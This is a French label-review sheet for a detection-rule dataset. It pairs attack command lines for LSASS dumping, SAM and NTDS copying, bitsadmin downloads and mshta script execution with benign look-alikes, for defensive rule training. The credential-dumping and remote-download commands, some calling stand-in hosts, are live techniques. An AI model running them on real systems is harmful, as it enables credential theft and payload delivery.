# Relecture des étiquettes : lot dev

Si une étiquette est fausse, corrigez le fichier dans `data/scenarios/` puis relancez `python -m sigmaforge.dataset`.

## T1003.001 : Copie de la mémoire de LSASS par comsvcs

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | otrf | `"C:\Windows\System32\rundll32.exe" C:\windows\System32\comsvcs.dll MiniDump 756 C:\Users\wardog\AppData\Local\Temp\lsass-comsvcs.dmp full` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `WORKSTATION5\wardog` | Vraie attaque : copie de LSASS dans Temp. |
| ATTAQUE | synthetic | `rundll32 comsvcs.dll,#24 712 C:\Windows\Temp\l.dmp full` | `C:\Windows\System32\cmd.exe` | `NT AUTHORITY\SYSTEM` | Fonction appelée par son numéro, sans le mot MiniDump. |
| ATTAQUE | synthetic | `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 644 C:\ProgramData\d.bin full` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `NT AUTHORITY\SYSTEM` | Le fichier de sortie ne finit pas par .dmp. |
| ATTAQUE | synthetic | `RUNDLL32.EXE COMSVCS.DLL,MiniDump 700 c:\temp\x.dmp full` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Même attaque, outil et DLL en majuscules. |
| normal | synthetic | `rundll32.exe shell32.dll,Control_RunDLL desk.cpl` | `C:\Windows\explorer.exe` | `CORP\a.martin` | Ouverture des paramètres d'affichage. |
| normal | synthetic | `rundll32.exe printui.dll,PrintUIEntry /il` | `C:\Windows\explorer.exe` | `CORP\adm_dupont` | Ajout d'une imprimante. |
| normal | synthetic | `regsvr32.exe /s C:\Windows\System32\comsvcs.dll` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Réparation de COM+ : même DLL, aucune copie mémoire. |
| normal | synthetic | `procdump.exe -ma w3wp.exe C:\Dumps\w3wp.dmp` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Débogage d'un site web : copie mémoire, mais pas de LSASS. |

## T1003.002 : Copie de la base SAM par reg.exe

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | otrf | `"C:\windows\system32\reg.exe" save HKLM\sam sam` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `THESHIRE\pgustavo` | Vraie attaque : copie de la ruche SAM. |
| ATTAQUE | synthetic | `REG.EXE SAVE hklm\SAM C:\Temp\s.hiv` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Même attaque, casse différente. |
| ATTAQUE | synthetic | `reg save HKEY_LOCAL_MACHINE\SAM s.hiv` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Nom long de la ruche. |
| ATTAQUE | synthetic | `reg save HKLM\SECURITY C:\Windows\Temp\sec.sav` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `NT AUTHORITY\SYSTEM` | Ruche SECURITY au lieu de SAM. |
| normal | synthetic | `reg save HKCU\Software\MonApp backup.hiv` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | Sauvegarde des réglages d'une application. |
| normal | synthetic | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v ProductName` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | Lecture de la version de Windows. |
| normal | synthetic | `reg export HKLM\SOFTWARE\Contoso D:\Backup\contoso.reg` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Export de la configuration d'un logiciel. |
| normal | synthetic | `reg save HKLM\SAM D:\Backup\sam.hiv /y` | `C:\Program Files\Contoso Backup\agent.exe` | `CORP\svc_backup` | Sauvegarde légitime : même commande que l'attaque, seul le contexte change. |

## T1003.003 : Copie de la base NTDS par ntdsutil

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | otrf | `ntdsutil  "ac i ntds" "ifm" "create full C:\Windows\Temp\ntds_T1003" q q` | `C:\Windows\System32\cmd.exe` | `PANDALAB\Administrator` | Vraie attaque : copie complète dans Windows\Temp. |
| ATTAQUE | synthetic | `ntdsutil.exe "activate instance ntds" ifm "create full C:\Users\Public\n" quit quit` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_dupont` | Mots entiers au lieu des abréviations. |
| ATTAQUE | synthetic | `ntdsutil "ac i ntds" "ifm" "create sysvol full C:\ProgramData\x" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Copie avec SYSVOL. |
| ATTAQUE | synthetic | `NTDSUTIL.EXE "ac in ntds" "ifm" "cr fu C:\temp\d" q q` | `C:\Windows\System32\cmd.exe` | `NT AUTHORITY\SYSTEM` | Abréviations plus courtes, outil en majuscules. |
| normal | synthetic | `ntdsutil "activate instance ntds" files info quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Lecture de la taille et de l'emplacement de la base. |
| normal | synthetic | `ntdsutil roles connections "connect to server dc01" quit quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Gestion des rôles du domaine. |
| normal | synthetic | `ntdsutil "metadata cleanup" quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Nettoyage d'un ancien contrôleur. |
| normal | synthetic | `ntdsutil "activate instance ntds" ifm "create full D:\IFM\DC-Paris" quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | IFM légitime pour installer un contrôleur : seul le dossier change. |

## T1197 : Téléchargement par bitsadmin

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | otrf | `bitsadmin.exe  /transfer /Download /priority Foreground https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1197/T1197.md C:\Users\wardog\AppData\Local\Temp\bitsadmin1_flag.ps1` | `C:\Windows\System32\cmd.exe` | `WORKSTATION5\wardog` | Vraie attaque : fichier téléchargé et enregistré en script PowerShell dans Temp. |
| ATTAQUE | synthetic | `bitsadmin /transfer maj /download /priority high http://203.0.113.10/outil.exe C:\Users\Public\outil.exe` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\a.martin` | Programme téléchargé depuis une adresse IP vers un dossier public. |
| ATTAQUE | synthetic | `BITSADMIN.EXE /addfile job1 https://example.net/a.dll C:\ProgramData\a.dll` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | Même but avec /addfile, sans /transfer, en majuscules. |
| ATTAQUE | synthetic | `bitsadmin.exe /rawreturn /transfer getfile http://example.net/p.txt C:\Users\a.martin\AppData\Roaming\p.ps1` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | Fichier .txt enregistré en script .ps1. |
| normal | synthetic | `bitsadmin /list /allusers` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | L'administrateur liste les transferts en cours. |
| normal | synthetic | `bitsadmin /info job1 /verbose` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Lecture de l'état d'un transfert. |
| normal | synthetic | `bitsadmin /transfer inventaire /download /priority normal http://deploy.corp.local/agents/inventaire.msi C:\Windows\Temp\inventaire.msi` | `C:\Windows\System32\cmd.exe` | `NT AUTHORITY\SYSTEM` | Vrai téléchargement, mais depuis le serveur interne de déploiement. |
| normal | synthetic | `bitsadmin /reset` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Vidage de la file de transferts. |

## T1218.005 : Exécution de script par mshta

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | otrf | `mshta  vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""powershell -noexit -command Get-Service sysmon"":close")` | `C:\Windows\System32\cmd.exe` | `WORKSTATION5\wardog` | Vraie attaque : VBScript qui lance PowerShell. |
| ATTAQUE | synthetic | `mshta.exe http://203.0.113.10/facture.hta` | `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE` | `CORP\a.martin` | HTA distant lancé par Word. |
| ATTAQUE | synthetic | `mshta javascript:var s=new ActiveXObject('WScript.Shell');s.Run('calc.exe');close();` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | JavaScript écrit dans la commande. |
| ATTAQUE | synthetic | `"C:\Windows\System32\mshta.exe" "C:\Users\a.martin\Downloads\facture.hta"` | `C:\Windows\explorer.exe` | `CORP\a.martin` | HTA téléchargé puis ouvert par la victime. |
| normal | synthetic | `"C:\Windows\System32\mshta.exe" "C:\Program Files\Contoso\Support\aide.hta"` | `C:\Windows\explorer.exe` | `CORP\a.martin` | Aide d'un logiciel installé. |
| normal | synthetic | `mshta.exe "C:\Program Files (x86)\Imprimante\config.hta"` | `C:\Program Files (x86)\Imprimante\setup.exe` | `CORP\adm_dupont` | Configuration d'une imprimante. |
| normal | synthetic | `mshta.exe` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | Lancé sans argument : aucun script. |
| normal | synthetic | `notepad.exe C:\Scripts\facture.hta` | `C:\Windows\explorer.exe` | `CORP\adm_dupont` | Un HTA lu dans le Bloc-notes n'est pas exécuté. |

## Bruit de fond commun aux 5 scénarios

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| normal | otrf | `C:\Windows\system32\svchost.exe -k netsvcs -p -s wlidsvc` | `C:\Windows\System32\services.exe` | `NT AUTHORITY\SYSTEM` | Service Windows. |
| normal | otrf | `C:\Windows\system32\svchost.exe -k wsappx -p -s AppXSvc` | `C:\Windows\System32\services.exe` | `NT AUTHORITY\SYSTEM` | Service Windows. |
| normal | otrf | `"C:\Windows\system32\BackgroundTaskHost.exe" -ServerName:BackgroundTaskHost.WebAccountProvider` | `C:\Windows\System32\svchost.exe` | `PANDALAB\Administrator` | Tâche de fond Windows. |
| normal | otrf | `C:\Windows\System32\smartscreen.exe -Embedding` | `C:\Windows\System32\svchost.exe` | `PANDALAB\Administrator` | Protection SmartScreen. |
| normal | otrf | `C:\Windows\System32\svchost.exe -k netsvcs -p -s NetSetupSvc` | `C:\Windows\System32\services.exe` | `NT AUTHORITY\SYSTEM` | Service Windows. |
| normal | otrf | `"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /ua /installsource scheduler` | `C:\Windows\System32\svchost.exe` | `NT AUTHORITY\SYSTEM` | Mise à jour de Edge. |
| normal | otrf | `C:\Windows\system32\wbem\wmiprvse.exe -Embedding` | `C:\Windows\System32\svchost.exe` | `NT AUTHORITY\SYSTEM` | Service WMI. |
| normal | otrf | `C:\Windows\System32\rundll32.exe C:\Windows\System32\shell32.dll,SHCreateLocalServerRunDll {995C996E-D918-4a8c-A302-45719A6F4EA7} -Embedding` | `C:\Windows\System32\svchost.exe` | `PANDALAB\Administrator` | rundll32 utilisé normalement par Windows. |
| normal | otrf | `C:\Windows\system32\CompatTelRunner.exe -m:appraiser.dll -f:DoScheduledTelemetryRun -cv:zi+ctwy+9U2qsMeD.2` | `C:\Windows\System32\CompatTelRunner.exe` | `NT AUTHORITY\SYSTEM` | Télémétrie Windows. |
| normal | otrf | `C:\Windows\system32\CompatTelRunner.exe -m:pcasvc.dll -f:QueryEncapsulationSettings -cv:qBYt2hpQV0OmJPMg.5` | `C:\Windows\System32\CompatTelRunner.exe` | `NT AUTHORITY\SYSTEM` | Télémétrie Windows. |
